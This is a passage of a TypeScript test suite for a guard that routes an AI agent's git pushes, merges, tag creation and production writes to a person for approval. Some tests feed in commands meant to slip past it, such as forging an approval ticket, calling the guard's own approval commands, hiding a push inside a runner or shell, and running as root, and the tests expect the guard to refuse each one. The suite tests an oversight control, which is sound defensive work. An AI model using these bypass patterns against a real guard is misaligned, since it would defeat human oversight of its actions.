  expect(changedFacts(before, await pinOperation(merge))).toStrictEqual(["head changed"]);
});

// guardDefault's reads, answered from a table by their words; any other read fails, as one
// that cannot reach its host. The policy says merge_reversible, and origin is $url.
function world(url: string, extra: Record<string, string | Error> = {}): Read {
  const table: Record<string, string | Error> = {
    "bercail policy show --json /r": JSON.stringify({ policy: { merge_reversible: true }, entire: false }),
    "git -C /r remote get-url --all origin": url,
    "git -C /r remote get-url --push --all origin": url,
    ...extra,
  };
  return async (command, args) => {
    const got = table[[command.split("/").pop(), ...args].join(" ")];
    if (got === undefined || got instanceof Error) throw got ?? new Error(`${command} ${args.join(" ")}: unreachable`);
    return got;
  };
}
const entireUrl = "entire://aws-us-east-2.entire.io/et/acme/app";
const push = (url: string, ref = "refs/heads/feature"): GuardFacts => ({
  kind: "push",
  dir: "/r",
  gitDir: "/r/.git",
  url,
  refspecs: [`${"a".repeat(40)}:${ref}`],
});
const merge: GuardFacts = {
  kind: "trail merge",
  checkout: "/r",
  trailId: "01TRAIL",
  change: "app/7",
  head: "f".repeat(40),
  base: "main",
  stack: { beneath: [], base: "main" },
};
const link = (...flags: string[]): GuardFacts => ({
  kind: "command",
  dir: "/r",
  argv: ["entire", "trail", "link", "87", ...flags, "--no-auto-merge"],
});
const viewed = (repo: string, isPrivate: unknown): Record<string, string> => ({
  [`entire repo view ${entireUrl} --json`]: JSON.stringify({ repo, private: isPrivate, repoId: "01REPO" }),
});
const shown = (forge: string, project: string) => ({
  "entire trail show app/7 --json": JSON.stringify({ id: "01TRAIL", project: { reference: { forge, project } } }),
});
// entire trail show 87 --json, for a link: a trail in planning prints no changes.
const linkedTrail = (changes?: Record<string, unknown>[]) => ({
  "entire trail show 87 --json": JSON.stringify({
    id: "01TRAIL",
    project: { reference: { forge: "et", project: "acme" } },
    changes,
  }),
});
const github = (visibility: string) => ({
  "gh repo view github.com/acme/app --json visibility,id": JSON.stringify({ visibility, id: "R_1" }),
});

test.each([
  ["a cleanup, always", { kind: "cleanup", worktree: "/w", branch: null, head: "a".repeat(40) }, world(""), true],
  [
    "a cleanup --gone, always",
    { kind: "cleanup", gone: true, path: "/w", repo: "/r", branch: null, handoffs: 1 },
    world(""),
    true,
  ],
  [
    "a push to a private GitHub origin",
    push("git@github.com:acme/app.git"),
    world("git@github.com:acme/app.git", github("PRIVATE")),
    true,
  ],
  [
    "a push to its trunk, under merge_reversible",
    push("git@github.com:acme/app.git", "refs/heads/main"),
    world("git@github.com:acme/app.git", github("PRIVATE")),
    true,
  ],
  ["a push to a private Entire origin", push(entireUrl), world(entireUrl, viewed("/et/acme/app", true)), true],
  [
    "a push to a private Entire origin, named as entire 0.13.7 names it",
    push(entireUrl),
    world(entireUrl, viewed("et/acme/app", true)),
    true,
  ],
  ["a push to an origin on this machine", push("/srv/app.git"), world("/srv/app.git"), true],
  [
    "a trail merge in its own private Entire repo",
    merge,
    world(entireUrl, { ...viewed("/et/acme/app", true), ...shown("et", "acme") }),
    true,
  ],
  [
    "a trail link of a named branch in a private Entire repo",
    link("--branch", "b", "--base", "main"),
    world(entireUrl, { ...viewed("/et/acme/app", true), ...linkedTrail() }),
    true,
  ],
  // Waits: public, unknown, unreadable, another repo, or no merge_reversible.
  [
    "a push to a public GitHub origin",
    push("https://github.com/acme/app"),
    world("https://github.com/acme/app", github("PUBLIC")),
    false,
  ],
  [
    "a push to an internal GitHub origin",
    push("https://github.com/acme/app"),
    world("https://github.com/acme/app", github("INTERNAL")),
    false,
  ],
  [
    "a push whose visibility gh cannot read",
    push("https://github.com/acme/app"),
    world("https://github.com/acme/app"),
    false,
  ],
  ["a push to a public Entire origin", push(entireUrl), world(entireUrl, viewed("/et/acme/app", false)), false],
  [
    "a push where entire answers for another repo",
    push(entireUrl),
    world(entireUrl, viewed("/et/acme/other", true)),
    false,
  ],
  ["a push to another host", push("https://gitlab.com/acme/app.git"), world("https://gitlab.com/acme/app.git"), false],
  ["a push to a remote that is not origin", push("/srv/fork.git"), world("/srv/app.git"), false],
  [
    "a push where the policy does not say merge_reversible",
    push("/srv/app.git"),
    world("/srv/app.git", { "bercail policy show --json /r": JSON.stringify({ policy: { merge_reversible: false } }) }),
    false,
  ],
  [
    "a push whose policy cannot be read",
    push("/srv/app.git"),
    world("/srv/app.git", { "bercail policy show --json /r": new Error("no bercail") }),
    false,
  ],
  [
    "a trail merge of another repo's change",
    merge,
    world("entire://aws-us-east-2.entire.io/et/acme/web", { ...shown("et", "acme") }),
    false,
  ],
  [
    "a trail merge in a GitHub-backed repo",
    merge,
    world("git@github.com:acme/app.git", { ...github("PRIVATE"), ...shown("gh", "acme") }),
    false,
  ],
  [
    "a trail merge in a public Entire repo",
    merge,
    world(entireUrl, { ...viewed("/et/acme/app", false), ...shown("et", "acme") }),
    false,
  ],
  ["a trail merge whose trail cannot be read", merge, world(entireUrl, viewed("/et/acme/app", true)), false],
  [
    "a trail merge that takes the trails beneath it in its stack",
    { ...merge, stack: { beneath: ["app/5"], base: "main" } },
    world(entireUrl, { ...viewed("/et/acme/app", true), ...shown("et", "acme") }),
    false,
  ],
  [
    "a trail merge whose stack could not be read",
    { ...merge, stack: null },
    world(entireUrl, { ...viewed("/et/acme/app", true), ...shown("et", "acme") }),
    false,
  ],
  ["a trail link of the current branch", link(), world(entireUrl, viewed("/et/acme/app", true)), false],
  [
    "a trail link that takes the repository's auto-merge default",
    { ...link(), argv: ["entire", "trail", "link", "87", "--branch", "b"] } as GuardFacts,
    world(entireUrl, viewed("/et/acme/app", true)),
    false,
  ],
  [
    "a trail link that creates a branch",
    link("--branch", "b", "--branch-action", "create"),
    world(entireUrl, viewed("/et/acme/app", true)),
    false,
  ],
  [
    "a trail link to a path that is named entire",
    {
      ...link("--branch", "b"),
      argv: ["/tmp/x/entire", "trail", "link", "87", "--branch", "b", "--no-auto-merge"],
    } as GuardFacts,
    world(entireUrl, viewed("/et/acme/app", true)),
    false,
  ],
  [
    "a push to an origin that pushes elsewhere than it fetches",
    push("/srv/app.git"),
    world("/srv/app.git", { "git -C /r remote get-url --all origin": "/srv/fork.git" }),
    false,
  ],
  [
    "a push to an origin with two push URLs",
    push("/srv/app.git"),
    world("/srv/app.git", { "git -C /r remote get-url --push --all origin": "/srv/app.git\n/srv/fork.git" }),
    false,
  ],
  [
    "a push to Entire's mirror of a GitHub repo",
    push("entire://aws-us-east-2.entire.io/gh/acme/app"),
    world("entire://aws-us-east-2.entire.io/gh/acme/app", github("PRIVATE")),
    false,
  ],
  [
    "a push where entire names no repo ID",
    push(entireUrl),
    world(entireUrl, {
      [`entire repo view ${entireUrl} --json`]: JSON.stringify({ repo: "/et/acme/app", private: true }),
    }),
    false,
  ],
  [
    "a trail link to another repo",
    link("--branch", "b", "--repo", "et/acme/web"),
    world(entireUrl, viewed("/et/acme/app", true)),
    false,
  ],
  [
    "any other command",
    { kind: "command", dir: "/r", argv: ["entire", "brain", "remember", "x"] },
    world(entireUrl),
    false,
  ],
  [
    "a private Entire repo created from a private, reversible repo",
    {
      kind: "command",
      dir: "/r",
      argv: ["entire", "repo", "create", "web", "--project", "acme", "--visibility", "private"],
    },
    world(entireUrl, viewed("/et/acme/app", true)),
    false,
  ],
] as const)("%s: defaults %s", async (_name, facts, read, defaults) => {
  vi.stubEnv("ENTIRE_BIN", undefined);
  const got = await guardDefault(facts as GuardFacts, read);
  expect(got.defaults, got.why).toBe(defaults);
  expect(got.why).toMatch(/\S/);
});

test("a push in an Entire repo whose hook sends checkpoints to another remote waits; one that keeps them, or sends them to origin, defaults", async () => {
  const top = join(dir, "top");
  mkdirSync(join(top, ".entire"), { recursive: true });
  const facts: GuardFacts = { ...push("/srv/app.git"), dir: top } as GuardFacts;
  const read = async (command: string, args: string[]) =>
    command.endsWith("bercail")
      ? JSON.stringify({ policy: { merge_reversible: true }, entire: true })
      : args.includes("--all")
        ? "/srv/app.git"
        : Promise.reject(new Error("unreachable"));
  const settings = (value: unknown, file = "settings.json") =>
    writeFileSync(join(top, ".entire", file), JSON.stringify(value));
  settings({ strategy_options: {} });
  expect(await guardDefault(facts, read)).toMatchObject({ defaults: true });
  settings({ strategy_options: { checkpoint_remote: { provider: "github", repo: "acme/transcripts" } } });
  expect(await guardDefault(facts, read)).toMatchObject({ defaults: false, why: expect.stringMatching(/checkpoints/) });
  settings({ strategy_options: { push_sessions: false } }, "settings.local.json");
  expect(await guardDefault(facts, read)).toMatchObject({ defaults: true });
});

// A landed CI ref delete (bercail-3cyq) under no merge_reversible, on a public GitHub origin
// or one on this machine: it defaults only for land's own refs on that origin, none of them
// symbolic there, and, with Entire's pre-push hook on, only where the trusted policy already
// lets a push to a branch run unasked.
const landedSha = "c".repeat(40);
const landRef = `refs/heads/bercail-land/feature/${landedSha}`;
const ghOrigin = "git@github.com:acme/app.git";
test.each([
  ["land's own ref, Entire off, pushes ask", true, ghOrigin, landRef, false, "ask"],
  ["land's own ref, Entire on, branch pushes run", true, ghOrigin, landRef, true, "branch"],
  ["land's own ref, Entire on, every push runs", true, ghOrigin, landRef, true, "main"],
  ["land's own ref, Entire on, pushes ask", false, ghOrigin, landRef, true, "ask"],
  ["land's own ref, Entire on, a push value it does not know", false, ghOrigin, landRef, true, "all"],
  ["a name not ending in its commit", false, ghOrigin, "refs/heads/bercail-land/feature-2", false, "main"],
  [
    "a ref named for another commit",
    false,
    ghOrigin,
    `refs/heads/bercail-land/feature/${"d".repeat(40)}`,
    false,
    "main",
  ],
  ["a delete on a remote other than origin", false, "git@github.com:acme/fork.git", landRef, false, "main"],
  ["a delete on an Entire origin", false, entireUrl, landRef, false, "main"],
  ["land's own ref on this machine", true, "/srv/app.git", landRef, false, "ask"],
  ["a symbolic ref on this machine", false, "/srv/app.git", landRef, false, "ask"],
] as const)("a landed CI ref delete, %s: defaults %s", async (name, defaults, url, ref, entire, push) => {
  const facts: GuardFacts = {
    kind: "push",
    dir: "/r",
    gitDir: "/r/.git",
    url,
    refspecs: [],
    deletes: [{ ref, old: landedSha }],
  };
  const read = world(url.includes("fork") ? ghOrigin : url, {
    "bercail policy show --json /r": JSON.stringify({ policy: { merge_reversible: false, push }, entire }),
    [`git --git-dir /srv/app.git for-each-ref --format=%(symref) ${landRef}`]: name.includes("symbolic")
      ? "refs/heads/main\n"
      : "\n",
  });
  const got = await guardDefault(facts, read);
  expect(got.defaults, got.why).toBe(defaults);
  if (defaults) expect(got.why).toMatch(/^each ref it deletes is land's own, at a commit on the default branch of /);
});

// The guard in Shep's session (BERCAIL_ROLE=shep) or a desk's: exec stands in for
// bercail policy show, entire agent-help, push-approval and hc run; hc does what `hc` says.
function session(
  role: string,
  hc: (args: string[]) => { code: number; stderr?: string } = () => ({ code: 1 }),
  cwd = repo,
) {
  vi.stubEnv("BERCAIL_ROLE", role);
  vi.stubEnv("XDG_STATE_HOME", join(dir, "state"));
  const handlers: Record<string, (event: unknown, ctx: unknown) => Promise<unknown>> = {};
  const exec = vi.fn(async (cmd: string, args: string[]) => {
    if (cmd === "hc") return { stdout: "", stderr: "", ...hc(args) };
    if (args[0] === "policy")
      return { code: 0, stdout: JSON.stringify({ repo: args.at(-1), policy: { push: "ask" } }), stderr: "" };
    if (args[0] === "shep")
      return { code: 0, stdout: JSON.stringify({ approved: approve, url: "/srv/app.git" }), stderr: "" };
    return { code: 0, stdout: "{}", stderr: "" };
  });
  const confirm = vi.fn(async () => false);
  guard({ on: (name: string, handler: never) => (handlers[name] = handler), registerCommand() {}, exec } as never);
  const ctx = { hasUI: true, cwd, ui: { confirm }, sessionManager: { getSessionId: () => "shep-session" } };
  let calls = 0;
  // The input Pi runs, as the last tool_call left it.
  const ran = { command: "" };
  // Pi ends the assistant message, then checks its calls. ended: false checks a call with no
  // message_end. siblings: the commands of the message's other bash calls, as Pi parsed them,
  // or another tool's call as { tool, args }.
  const message = async (command: string, { ended = true, siblings = [] as unknown[] } = {}) => {
    const id = `c${calls++}`;
    const content = [command, ...siblings].map((text, i) => {
      const other = (text as { tool?: unknown })?.tool;
      return {
        type: "toolCall",
        id: i ? `${id}-${i}` : id,
        name: typeof other === "string" ? other : "bash",
        arguments: typeof other === "string" ? (text as { args: unknown }).args : { command: text },
      };
    });
    if (ended) await handlers.message_end({ message: { role: "assistant", content } }, ctx);
    return content;
  };
  const checkBash = async (id: string, command: string) => {
    const input = { command };
    const result = (await handlers.tool_call({ toolName: "bash", toolCallId: id, input }, ctx)) as
      | { block: true; reason: string }
      | undefined;
    ran.command = input.command;
    return result;
  };
  const bash = async (command: string, options?: Parameters<typeof message>[1]) =>
    checkBash((await message(command, options))[0].id, command);
  return { bash, message, checkBash, confirm, exec, ran };
}
let approve: string | null = null;
const asks = () => join(dir, "state/bercail/guard-asks");
// Every kind of ask the guard makes in Shep's session today.
const askFixtures = () => [
  `git -C ${repo} push origin feature`,
  `git -C ${repo} tag v1.0.0`,
  `git -C ${repo} push origin feature && git -C ${repo} push origin main`,
  "gh release create v1.0.0",
  "gh pr create --fill",
  `bercail cleanup ${repo}`,
  `bercail cleanup --gone ${repo}.gone`,
  `cd ${repo} && entire trail merge 41`,
  `bercail job merge trail:41 --repo ${repo}`,
  "entire brain distill --dry-run",
  "entire frob",
  Array.from({ length: 9 }, (_, i) => `git -C /r${i} push origin f`).join("; "),
];

test("Shep's session never waits on a guard confirm: every ask is handed off or refused", async () => {
  const shep = session("shep");
  trail([change(7)]);
  for (const command of askFixtures()) {
    const got = await shep.bash(command);
    expect(got, command).toMatchObject({
      block: true,
      reason: expect.stringMatching(/Shep's session never waits on a confirm|Handed off/),
    });
  }
  expect(shep.confirm).not.toHaveBeenCalled();
  // A desk gets one dialog for each of them, but for a trail merge, which only Shep runs, and
  // several pushes in one command, which are several asks.
  const desk = session("");
  for (const command of askFixtures()) {
    const before = desk.confirm.mock.calls.length;
    await desk.bash(command);
    expect(desk.confirm.mock.calls.length - before, command).toBe(
      /trail merge|job merge|(&&|;) git/.test(command) ? 0 : 1,
    );
  }
});

// bercail-lgrx: Shep sent a ready event's trunk push and its CI-ref delete in one message.
// Pi checks every call of a message before it runs any, so the delete read the old trunk.
test("a CI-ref delete beside its trunk push is refused before any read; sent alone after the push, it goes to its card", async () => {
  const shep = session("shep", (args) => {
    markStart(args.at(-1)!, "started");
    return { code: 0 };
  });
  git("push", "-q", "origin", "main");
  execFileSync("git", ["-C", origin, "symbolic-ref", "HEAD", "refs/heads/main"]);
  git("commit", "-q", "--allow-empty", "-m", "landed");
  const sha = git("rev-parse", "HEAD");
  const ref = `refs/heads/bercail-land/feature/${sha}`;
  git("push", "-q", "origin", `${sha}:${ref}`);
  const trunkPush = `git -C ${repo} push origin ${sha}:main`;
  expect(await shep.bash(landDelete(ref, sha), { siblings: [trunkPush] })).toStrictEqual({
    block: true,
    reason: expect.stringMatching(/^A leased delete goes alone in its message: .* once the trunk push has returned\.$/),
  });
  expect(existsSync(asks())).toBe(false);
  // A git variable in Shep's environment, another reason it is not alone, changes neither way.
  vi.stubEnv("GIT_CONFIG", "/dev/null");
  expect((await shep.bash(landDelete(ref, sha), { siblings: ["pwd"] }))?.reason).toMatch(/^A leased delete goes alone/);
  expect((await shep.bash(landDelete(ref, sha)))?.reason).not.toMatch(/^A leased delete goes alone/);
  vi.stubEnv("GIT_CONFIG", undefined);
  // Pi runs the push; the delete, sent next on its own, reads the trunk that push moved.
  git("push", "-q", "origin", `${sha}:main`);
  expect(await shep.bash(landDelete(ref, sha))).toMatchObject({
    block: true,
    reason: expect.stringMatching(/^Handed off, not run: .*delete of/),
  });
  const [name] = readdirSync(asks()).filter((n) => n.endsWith(".json"));
  expect(JSON.parse(readFileSync(join(asks(), name), "utf8"))).toMatchObject({
    facts: { kind: "push", dir: repo, url: origin, deletes: [{ ref, old: sha }] },
  });
});

test("Shep's bercail job merge goes to a card as a trail merge; its supersede runs with a warning", async () => {
  const shep = session("shep", (args) => {
    markStart(args.at(-1)!, "started");
    return { code: 0 };
  });
  publishBranches();
  trail([change(7)]);
  const got = await shep.bash(`bercail job merge trail:41 --repo ${repo}`);
  expect(got).toMatchObject({
    block: true,
    reason: expect.stringMatching(/^Handed off, not run: .*trail merge of app\/7/),
  });
  const [name] = readdirSync(asks()).filter((n) => n.endsWith(".json"));
  expect(JSON.parse(readFileSync(join(asks(), name), "utf8"))).toMatchObject({
    op: { kind: "trail merge", dir: repo, trail: "41", job: "trail:41" },
    facts: { kind: "trail merge", change: "app/7", job: "trail:41" },
  });
  expect(await shep.bash(`bercail job supersede trail:41 --with trail:25 --repo ${repo}`)).toBeUndefined();
  expect(shep.confirm).not.toHaveBeenCalled();
});

test("Shep's quoted Brain memory, a local Brain setup change, its trail link, and an Entire repo create or grant go to cards as the words they run", async () => {
  const shep = session("shep", (args) => {
    markStart(args.at(-1)!, "started");
    return { code: 0 };
  });
  const tickets = () => readdirSync(asks()).filter((n) => n.endsWith(".json"));
  for (const [command, argv] of [
    [
      `cd ${repo} && entire brain remember "Run tests; never | pipe them" --json`,
      ["entire", "brain", "remember", "Run tests; never | pipe them", "--json"],
    ],
    // bercail-a18pj: a Brain change the person picked goes to their Allow, not back to them.
    [
      `cd ${repo} && entire brain workspace remove bercail gh/simoncrypta/bercail`,
      ["entire", "brain", "workspace", "remove", "bercail", "gh/simoncrypta/bercail"],
    ],
    [`cd ${repo} && entire brain setup --uninstall-daemon`, ["entire", "brain", "setup", "--uninstall-daemon"]],
    // bercail-yye4l: so does ending its hosted sync.
    [`cd ${repo} && entire brain disconnect`, ["entire", "brain", "disconnect"]],
    [
      `cd ${repo} && entire trail link 41 --branch feature --base main --no-auto-merge`,
      ["entire", "trail", "link", "41", "--branch", "feature", "--base", "main", "--no-auto-merge"],
    ],
    // bercail-1uzz: the card shows the name, project and visibility, or the repo, user and role.
    [
      `cd ${repo} && entire repo create lesentiel-design --project lesentiel --visibility private`,
      ["entire", "repo", "create", "lesentiel-design", "--project", "lesentiel", "--visibility", "private"],
    ],
    [
      `cd ${repo} && entire repo grant add /et/lesentiel/lesentiel-design github:alice --role reader`,
      ["entire", "repo", "grant", "add", "/et/lesentiel/lesentiel-design", "github:alice", "--role", "reader"],
    ],
  ] as const) {
    const before = existsSync(asks()) ? tickets() : [];
    const got = await shep.bash(command);
    const [name] = tickets().filter((n) => !before.includes(n));
    expect(got, command).toStrictEqual({
      block: true,
      reason: expect.stringContaining(`Handed off, not run: the person answers this command ${argvText([...argv])} on`),
    });
    expect(JSON.parse(readFileSync(join(asks(), name), "utf8"))).toMatchObject({
      command,
      op: { kind: "command", dir: repo, argv },
      facts: { kind: "command", dir: repo, argv },
    });
  }
  expect(shep.confirm).not.toHaveBeenCalled();
});

test("Shep's production write goes to a card as the op run argv it runs, and a git push through a runner does not", async () => {
  const started: string[][] = [];
  const shep = session("shep", (args) => {
    started.push(args);
    markStart(args.at(-1)!, "started");
    return { code: 0 };
  });
  const tickets = () => (existsSync(asks()) ? readdirSync(asks()).filter((n) => n.endsWith(".json")) : []);
  const script = `${repo}/apps/api/scripts/add-technician.ts`;
  const argv = [
    "op",
    "run",
    "--env-file=api.env",
    "--",
    "env",
    "WRANGLER_SEND_METRICS=false",
    "vpx",
    script,
    "--remote",
  ];
  const got = await shep.bash(`cd ${repo} && ${argv.join(" ")}`);
  expect(got).toStrictEqual({
    block: true,
    reason: expect.stringContaining(`Handed off, not run: the person answers this command ${argvText(argv)} on`),
  });
  const [name] = tickets();
  expect(JSON.parse(readFileSync(join(asks(), name), "utf8"))).toMatchObject({
    reason: expect.stringMatching(/^This changes production or reads its secrets: a script run with --remote/),
    op: { kind: "command", dir: repo, argv },
    facts: { kind: "command", dir: repo, argv },
  });
  // Only the worker started, on the ticket: nothing ran the command.
  expect(started.map((args) => args.slice(-3))).toStrictEqual([["guard", "ask", name.replace(".json", "")]]);
  // As Shep wrote it on 2026-11-27, with ~ and ..: refused, with how to write it.
  expect(await shep.bash("cd ~/w/apps/infra && op run -- vpx ../api/scripts/add-technician.ts --remote")).toStrictEqual(
    {
      block: true,
      reason: expect.stringMatching(
        /a script run with --remote.*could not go to a Decisions card: it is not one command as written/,
      ),
    },
  );
  // A push it starts would go to a card that pins none of the push's facts: refused.
  expect(await shep.bash(`cd ${repo} && op run --env-file=gh.env -- git push origin feature`)).toStrictEqual({
    block: true,
    reason: expect.stringContaining("it starts git through op run or a runner"),
  });
  // So would a shell it starts, whose script the card would show only as text.
  expect(await shep.bash(`cd ${repo} && op run -- bash -c 'git push origin feature'`)).toStrictEqual({
    block: true,
    reason: expect.stringContaining("it starts bash through op run or a runner"),
  });
  expect(await shep.bash("sudo docker build -t app .")).toStrictEqual({
    block: true,
    reason: expect.stringMatching(/^Shep does not run commands as root/),
  });
  expect(tickets()).toStrictEqual([name]);
  expect(shep.confirm).not.toHaveBeenCalled();
});

// bercail-sa4nm: a card names the alias, and gt runs what its file says on the Allow.
test("a gt alias makes no card and is answered with the full command; an ordinary gt submit goes to one as before", async () => {
  const shep = session("shep", (args) => {
    markStart(args.at(-1)!, "started");
    return { code: 0 };
  });
  const tickets = () => (existsSync(asks()) ? readdirSync(asks()).filter((n) => n.endsWith(".json")) : []);
  const file = join(dir, "config/graphite/aliases");
  mkdirSync(join(dir, "config/graphite"), { recursive: true });
  writeFileSync(file, "bs submit --no-edit\nsubs submit\n");
  for (const [written, alias, full] of [
    ["gt bs --stack", "bs", "gt submit --no-edit --stack"],
    ["gt bs -m 'a b'", "bs", "gt submit --no-edit -m 'a b'"],
    [`gt --cwd ${repo} subs`, "subs", `gt --cwd ${repo} submit`],
    ["gt --cwd bs bs", "bs", "gt --cwd bs submit --no-edit"],
    // An option's value before the alias.
    ["gt --interactive false bs", "bs", "gt --interactive false submit --no-edit"],
    // Graphite's default alias, which its file can redefine.
    ["gt ss", "ss", "gt submit --stack"],
  ])
    expect(await shep.bash(`cd ${repo} && ${written}`), written).toStrictEqual({
      block: true,
      reason: expect.stringContaining(
        `gt ${alias} is a Graphite alias, and what it runs can change while a card is open. Run the full command instead: ${full}`,
      ),
    });
  // The gt a runner starts may read another alias file.
  expect(await shep.bash(`cd ${repo} && op run -- gt bs`)).toStrictEqual({
    block: true,
    reason: expect.stringContaining("it starts gt through op run or a runner"),
  });
  expect(tickets()).toStrictEqual([]);

  const argv = ["gt", "submit", "--stack"];
  const handed = {
    block: true,
    reason: expect.stringContaining("Handed off, not run: the person answers this command gt submit --stack on"),
  };
  expect(await shep.bash(`cd ${repo} && gt submit --stack`)).toStrictEqual(handed);
  const [name] = tickets();
  expect(JSON.parse(readFileSync(join(asks(), name), "utf8"))).toMatchObject({
    op: { kind: "command", dir: repo, argv },
    facts: { kind: "command", dir: repo, argv },
  });
  rmSync(file);
  expect(await shep.bash(`cd ${repo} && gt submit --stack`)).toStrictEqual(handed);
  // A file it cannot read may name submit: no card, and an open one is unchecked, not changed.
  mkdirSync(file);
  expect(await shep.bash(`cd ${repo} && gt submit --stack`)).toStrictEqual({
    block: true,
    reason: expect.stringContaining(
      "could not go to a Decisions card: Graphite's alias file: it cannot be read, so what gt runs is unknown",
    ),
  });
  await expect(pin("gt submit --stack", repo)).rejects.toBeInstanceOf(Unchecked);
  expect(tickets()).toHaveLength(2);
});

test("an ask handed off writes its ticket and starts its worker, which Shep is told of", async () => {
  let argv: string[] = [];
  const shep = session("shep", (args) => {
    argv = args;
    markStart(args.at(-1)!, "started");
    return { code: 0 };
  });
  const got = await shep.bash(`git -C ${repo} push origin feature`);
  const [name] = readdirSync(asks()).filter((n) => n.endsWith(".json"));
  const id = name.slice(0, -5);
  expect(got).toStrictEqual({
    block: true,
    reason: `Handed off, not run: the person answers this push of ${origin} refs/heads/feature on a Decisions card, and the worker guard-ask-${id} runs it only on their Allow, or, if nobody answers and the card says it defaults to Allow, at its deadline. Tell the person in one line that the card is up. Do not retry it, wait for it or run it another way; your turn goes on. Its outcome comes back as a guard event; report it then. No answer approved this push: it is not written the one way an answer can approve, git -C <absolute folder> push <remote> '<full hash>^{commit}:<full ref>' (a tag object: ^{tag}), with no flags and no special characters in the folder or ref.`,
  });
  expect(argv).toStrictEqual([
    "run",
    "--bg",
    "--name",
    `guard-ask-${id}`,
    "--cwd",
    asks(),
    "--outlive-parent",
    "--no-notify",
    "--rm",
    "--",
    "env",
    "BERCAIL_ROLE=shep",
    `XDG_STATE_HOME=${join(dir, "state")}`,
    `ENTIRE_BIN=${join(dir, "bin/entire")}`,
    "bercail",
    "guard",
    "ask",
    id,
  ]);
  const ticket = JSON.parse(readFileSync(join(asks(), name), "utf8"));
  expect(statSync(join(asks(), name)).mode & 0o777).toBe(0o600);
  expect(ticket).toMatchObject({
    id,
    command: `git -C ${repo} push origin feature`,
    cwd: repo,
    reason: "Allow this push to origin: feature? No keeps it local for the person.",
    op: { kind: "push", dir: repo, remote: "origin", refspecs: ["feature"] },
    facts: { kind: "push", url: origin, refspecs: [`${git("rev-parse", "feature")}:refs/heads/feature`] },
    shep: { session: "shep-session" },
  });
  expect(Date.parse(ticket.expires) - Date.parse(ticket.at)).toBe(3600000);
  // Its folder is the guard's: no agent writes a ticket, or starts a worker on one.
  const forged = await shep.bash(`echo '{}' > ${join(asks(), "0123456789ab.json")}`);
  expect(forged).toMatchObject({
    block: true,
    reason: expect.stringMatching(/decides what bercail's guard lets through/),
  });
  for (const command of [
    `bercail guard ask ${id}`,
    "bercail shep question guard-claim Q1@1 x",
    "bercail shep question guard-wait Q1@1 x",
    "bercail shep question guard-default Q1@1 x",
  ])
    expect(await shep.bash(command), command).toMatchObject({
      block: true,
      reason: expect.stringMatching(/the guard's/),
    });
});

// A card binds to the repo of the folder it acts in, which the ledger reads with git; from
// Shep's workspace there is none, so the worker failed after the handoff.
test("Shep's command from a folder in no git checkout is refused before a ticket or worker, and goes to a card once it cds into the checkout", async () => {
  const workspace = join(dir, "workspace");
  mkdirSync(workspace);
  const started: string[][] = [];
  const shep = session(
    "shep",
    (args) => {
      started.push(args);
      markStart(args.at(-1)!, "started");
      return { code: 0 };
    },
    workspace,
  );
  const command = "gh release edit v0.19.0 --repo simoncrypta/bercail --notes-file notes.md";
  expect(await shep.bash(command)).toStrictEqual({
    block: true,
    reason: expect.stringMatching(
      new RegExp(
        `could not go to a Decisions card: its card binds to the repo of ${workspace}, which the guard cannot resolve: git -C ${workspace} rev-parse: fatal: not a git repository.*; cd into the checkout of the repo it acts on\\.`,
      ),
    ),
  });
  expect(existsSync(asks()) ? readdirSync(asks()) : []).toStrictEqual([]);
  expect(started).toStrictEqual([]);
  // The refusal is in the guard's log, since there is no ticket to log it beside.
  const logged = readFileSync(join(dir, "state/bercail/guard-warnings.jsonl"), "utf8").trim().split("\n");
  expect(JSON.parse(logged.at(-1)!)).toMatchObject({
    command,
    kind: "refusal",
    reasons: [expect.stringContaining(`its card binds to the repo of ${workspace}, which the guard cannot resolve`)],
  });
  // A checkout whose git dir the ledger cannot resolve is refused as well: git's trimmed
  // answer names a folder that is not there.
  const work = join(dir, "work");
  execFileSync("git", ["init", "-q", `--separate-git-dir=${join(dir, "metadata ")}`, work]);
  expect(await shep.bash(`cd ${work} && ${command}`)).toStrictEqual({
    block: true,
    reason: expect.stringContaining(`its card binds to the repo of ${work}, which the guard cannot resolve: ENOENT`),
  });
  expect(started).toStrictEqual([]);
  expect(await shep.bash(`cd ${repo} && ${command}`)).toMatchObject({
    block: true,
    reason: expect.stringMatching(/^Handed off, not run: the person answers this command gh release edit /),
  });
  expect(started).toHaveLength(1);
  expect(shep.confirm).not.toHaveBeenCalled();
});

test("Shep's annotated release tag goes to a card that makes it on the person's Allow; a lightweight one is refused with the shape that does", async () => {
  const shep = session("shep", (args) => {
    markStart(args.at(-1)!, "started");
    return { code: 0 };
  });
  const head = git("rev-parse", "HEAD");
  const command = `git -C ${repo} tag -a v0.19.0 -m v0.19.0 ${head}`;
  const got = await shep.bash(command);
  expect(got).toStrictEqual({
    block: true,
    reason: expect.stringContaining(
      `Handed off, not run: the person answers this command git --no-replace-objects tag -a v0.19.0 -m v0.19.0 ${head} on`,
    ),
  });
  const [name] = readdirSync(asks()).filter((n) => n.endsWith(".json"));
  expect(JSON.parse(readFileSync(join(asks(), name), "utf8"))).toMatchObject({
    command,
    reason: expect.stringMatching(/^Allow this tag or release\?/),
    op: { kind: "command", dir: repo, argv: ["git", "tag", "-a", "v0.19.0", "-m", "v0.19.0", head] },
    facts: {
      kind: "command",
      dir: repo,
      argv: ["git", "--no-replace-objects", "tag", "-a", "v0.19.0", "-m", "v0.19.0", head],
    },
  });
  expect(git("tag", "-l")).toBe("");
  expect(await shep.bash(`git -C ${repo} tag v0.19.0 ${head}`)).toStrictEqual({
    block: true,
    reason: expect.stringContaining(
      "a tag is handed off only as git [-C DIR] tag -a v<version> -m <message> <commit hash>",
    ),
  });
  expect(shep.confirm).not.toHaveBeenCalled();
});

test("Shep's lease push of a desk's restack goes to a card pinned to both heads; a desk's is still blocked", async () => {
  const shep = session("shep", (args) => {
    markStart(args.at(-1)!, "started");
    return { code: 0 };
  });
  const { old, head } = restack();
  const command = leasePush(old, head);
  expect(await shep.bash(command)).toMatchObject({
    block: true,
    reason: expect.stringMatching(/^Handed off, not run: the person answers this force-with-lease push of /),
  });
  const [name] = readdirSync(asks()).filter((n) => n.endsWith(".json"));
  const lease = { ref: "refs/heads/feature", old };
  expect(JSON.parse(readFileSync(join(asks(), name), "utf8"))).toMatchObject({
    command,
    reason: expect.stringMatching(/^Allow this force-with-lease push to origin: .* replacing /),
    op: { kind: "push", dir: repo, remote: "origin", refspecs: [`${head}:refs/heads/feature`], lease },
    facts: { kind: "push", url: origin, refspecs: [`${head}:refs/heads/feature`], lease },
  });
  expect(shep.confirm).not.toHaveBeenCalled();
  const desk = session("");
  expect(await desk.bash(command)).toMatchObject({
